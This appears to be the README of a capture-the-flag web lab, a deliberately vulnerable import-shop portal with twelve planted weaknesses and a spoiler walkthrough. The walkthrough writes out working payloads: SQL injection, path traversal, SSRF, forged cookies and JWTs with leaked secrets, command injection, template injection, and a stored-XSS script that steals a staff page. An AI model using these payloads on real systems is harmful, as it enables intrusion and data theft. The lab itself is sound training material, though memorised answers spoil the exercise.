# Northwind

A **Web** room (Hard), a whole customer portal with twelve separate weaknesses. Northwind Traders imports food and drink and sells it on to shops; this is the site their buyers and their warehouse staff use. It was built in a hurry over several years, and it shows.

This is the flagship "find as many flags as you can" room, in the spirit of DVWA or OWASP Juice Shop, but with a flag per weakness that is different in every lab. The room **hides its flags**: a student sees only that there are twelve, and learns the name of each one when they capture it. There are no hints.

## How the room works

One container runs the whole site (Flask + SQLite, `app.py` and `shop.py`). A second machine, the **clerk** (`pwnlabs/page-reader`), is a real headless browser that opens new customer messages the way a staff member would; it exists only for the stored-XSS flag.

Every flag is read from the environment at start-up and placed where it is earned — in a file, a database row, a signed token, a response — never written in the page. The twelve, from the front of the house to the back:

| Key | Weakness | Where the flag is |
|---|---|---|
| `recon` | `robots.txt` names an old `/legacy/` folder nobody removed | `/legacy/CHANGELOG.txt` |
| `idor` | an order loads by its number, with no owner check | another customer's order note |
| `sqli` | the search builds SQL by hand | a staff-only `vault` table |
| `traversal` | the download link joins a path with no care | `config.ini`, below the files folder |
| `ssrf` | the image preview fetches any URL | the server's own `/internal/pricing` |
| `logic` | the cart trusts the quantity | the confirmation of an "impossible" order |
| `cookie` | a "remember me" cookie signed with a default secret | the VIP lounge |
| `massassign` | the profile form writes every field, `role` included | the staff warehouse page |
| `jwt` | `/admin` trusts the role inside the session token | the admin console |
| `cmdi` | staff diagnostics paste the host into a shell | the ops note file |
| `ssti` | a staff report builds a template from the title | the app config |
| `xss` | a customer message is shown to staff unescaped | the on-call pager, stolen from the clerk's browser |

Several of them chain: `traversal` hands you the signing key for `jwt` and the cookie secret for `cookie`; `massassign` (or a forged admin token) opens the staff tools where `cmdi`, `ssti` and `xss` live.

## Walkthrough (spoilers)

Flags are the `pwnlabs{...}` strings you find along the way; send each one as you get it.

### Around the front

- **recon.** `GET /robots.txt` disallows `/legacy/`. Open `/legacy/CHANGELOG.txt`: the launch sign-off line is a flag.
- **idor.** Open any trade account (register — a new one starts with $50 of store credit) and read `/orders/1`. It is not your order; its delivery note holds a flag.
- **sqli.** The search runs `... WHERE name LIKE '%<you>%'`. Reach the staff-only `vault` table:
  `/search?q=' UNION SELECT 'x', secret, 0 FROM vault-- `. The secret appears as a product name.
- **traversal.** The downloads come from a files folder, joined to your filename with no guard:
  `/download?file=../config.ini`. The file carries a flag and, next to it, `jwt_secret` and `cookie_secret`.
- **ssrf.** The supplier image preview fetches any URL. Point it at the server's own loopback, which the gateway cannot reach: `/preview?url=http://127.0.0.1:8090/internal/pricing`.

### Paying and remembering

- **logic.** Checkout only refuses a negative total or one above your credit. The Vintage Port 1983 costs $520, far above your $50. Add it once, then add a cheap item with a **negative** quantity (olives × −47) to pull the total down to a few dollars, and place the order. The confirmation note is the flag.
- **cookie.** The "remember me" cookie is `base64(json).hmac_sha256`, signed with `cookie_secret` — left at its default `changeme` (and readable through `traversal`). Forge one with `"vip": true` and open `/vip`.

### Into the back office

- **massassign.** On `/account`, the save form writes whatever fields it is given onto your row. Send a `role=staff` field with it; `/staff` now opens and shows a flag.
- **jwt.** The session token is a JWT signed `HS256` with `jwt_secret` (`butterfly` — a rockyou word, so it also cracks out of your own token with `hashcat -m 16500`, or read it through `traversal`). Forge a token with `"role": "admin"` and open `/admin`.
- **cmdi.** The staff diagnostics tool runs `nslookup <host>` in a shell, in the ops folder. Inject `x; cat notes.txt`; the note is the flag.
- **ssti.** The report title is rendered as a template. `{{ 7*7 }}` proves it; `{{ config['WAREHOUSE_REPORT_KEY'] }}` reads the flag out of the app config.
- **xss.** The warehouse staff read customer messages in a real browser, and a message is shown to them unescaped. Leave a message that runs in their browser, steals the on-call pager page and drops it on a public beacon:
  ```html
  <script>fetch('/staff/pager').then(r=>r.text()).then(t=>fetch('/beacon?d='+encodeURIComponent(t)))</script>
  ```
  Post it on `/contact`, wait a few seconds for the clerk to read it, then open `/beacon`.

`solve.py` does all twelve, in order.

## What to remember

No single flaw here is exotic; each is a common mistake a real developer makes under time pressure. The lesson of a big site is that weaknesses stack: an SSRF matters because it reaches an internal service, a path traversal matters because it leaks a signing key, a leaked key matters because a token is trusted. Fixing one door does not close the others.

## Check and build

```powershell
python tools/build.py northwind
python tools/check.py northwind
```
